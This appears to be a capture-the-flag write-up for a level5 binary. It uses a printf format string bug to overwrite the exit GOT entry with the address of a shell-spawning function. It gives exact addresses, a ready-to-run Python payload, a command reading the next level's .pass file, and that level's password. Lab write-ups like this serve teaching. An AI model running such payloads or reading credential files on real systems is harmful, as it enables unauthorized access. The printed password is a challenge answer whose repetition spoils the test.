# Exploiting level5 via Format String Vulnerability

---

```text
README: Exploiting level5 via Format String Vulnerability
This guide outlines the process used to exploit a format string vulnerability in the level5 binary to redirect execution and obtain a shell.

1. Vulnerability Analysis
The binary contains a format string vulnerability in the p() function, where printf is called with user-controlled input without a format specifier.


Vulnerable Code: printf(a0); inside p(char *a0).


Target: The function o() which executes system("/bin/sh").


Mechanism: Overwrite the Global Offset Table (GOT) entry of exit with the address of o().

2. Required Information
To build the exploit, the following addresses and offsets were gathered from the system:


Function o Address: 0x080484a4.


exit GOT Address: 0x08049838.


Stack Offset: 4 (Found by inputting AAAA %p... and locating 0x41414141).

3. Exploit Logic
We use the %n specifier to write the address of o into the exit GOT entry. When n() finishes, it calls exit(), which now points to o(), launching a shell.

Calculations:

Target Value (Decimal): 0x080484a4 = 134513828.

Padded Length: 134513828 - 4 (bytes for the GOT address) = 134513824.

4. Execution
The following command generates the payload and maintains an interactive session:

Bash
python -c 'import struct; print(struct.pack("<I", 0x08049838) + "%134513824d" + "%4$n")' > /tmp/payload
(cat /tmp/payload; echo; cat) | ./level5
5. Post-Exploitation
Once the shell is active:

Identity: Verify with whoami or id.

Retrieve Flag: Access the password for the next level:

Bash
cat /home/user/level6/.pass
Note: If the terminal is flooded with spaces, the printf buffer is clearing. Wait a few seconds before typing commands.


pass: d3b7bf1025225bd715fa8ccb54ef06ca70b9125ac855aeab4878217177f41a31
```
